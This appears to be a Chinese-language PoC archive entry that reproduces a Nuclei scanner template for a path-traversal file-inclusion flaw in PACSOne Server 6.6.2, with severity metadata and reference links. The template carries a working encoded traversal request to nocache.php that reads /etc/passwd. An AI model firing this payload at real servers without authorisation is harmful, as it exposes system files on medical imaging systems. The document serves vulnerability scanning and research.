---
title: 'pacsone-server-lfi: PACSOne Server 6.6.2 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: PACSOne Server 6.6.2
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pacsone-server-lfi.yaml
biupoc_url: https://poc.biu.life/ti/gDACYh4Cw7OBmR2tTg4fEQI6pnYg7rt-nLMGQj0-6ZEXofMuFbXcbl0tV5vNttPegU_hTQbVNXJ0prFX7aRfoODT5YRFYjaoNjj7cl6sC4jv08Jj
references:
- https://www.vulncheck.com/advisories/pacsone-server-dicom-web-viewer-directory-traversal-lfi
- https://cxsecurity.com/issue/WLB-2018010303
- https://www.exploit-db.com/exploits/43908
- https://github.com/projectdiscovery/nuclei-templates/issues/15275
- https://avd.aquasec.com/nvd/2018/cve-2018-25124/
- https://cve.imfht.com/ti_screenshot/2025-11-11/webpage-2025-11-11T06-06-21.065Z-6010b768549fac539da2.pdf
- https://viz.greynoise.io/tags/pacsone-server-lfi-attempt/
---

# pacsone-server-lfi: PACSOne Server 6.6.2 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gDACYh4Cw7OBmR2tTg4fEQI6pnYg7rt-nLMGQj0-6ZEXofMuFbXcbl0tV5vNttPegU_hTQbVNXJ0prFX7aRfoODT5YRFYjaoNjj7cl6sC4jv08Jj) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PACSOne Server 6.6.2
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PACSOne Server 6.6.2 is vulnerable to local file inclusion via its integrated DICOM Web Viewer.

## PoC

```yaml
id: pacsone-server-lfi

info:
  name: PACSOne Server 6.6.2 - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: PACSOne Server 6.6.2 is vulnerable to local file inclusion via its integrated DICOM Web Viewer.
  reference:
    - https://cxsecurity.com/issue/WLB-2018010303
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: pacsone,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/pacsone/nocache.php?path=..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2f.%2fzpx%2f..%2fpasswd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 4a0a004730450220100907f378356e6403c6269abf53c78c8d75bb10cf62edd3dd770fddf95ef24b022100d2f6287a096a194ec051a8b49fecf77b11a5b1e8b4936b4bc4b7c125c8e398b2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pacsone-server-lfi-pacsone-server-6-6-2-local-file-inclusion.yaml`](../../pocs/2025/2025_pacsone-server-lfi-pacsone-server-6-6-2-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pacsone-server-lfi.yaml
- https://www.vulncheck.com/advisories/pacsone-server-dicom-web-viewer-directory-traversal-lfi
- https://cxsecurity.com/issue/WLB-2018010303
- https://www.exploit-db.com/exploits/43908
- https://github.com/projectdiscovery/nuclei-templates/issues/15275
- https://avd.aquasec.com/nvd/2018/cve-2018-25124/
- https://cve.imfht.com/ti_screenshot/2025-11-11/webpage-2025-11-11T06-06-21.065Z-6010b768549fac539da2.pdf
- https://viz.greynoise.io/tags/pacsone-server-lfi-attempt/
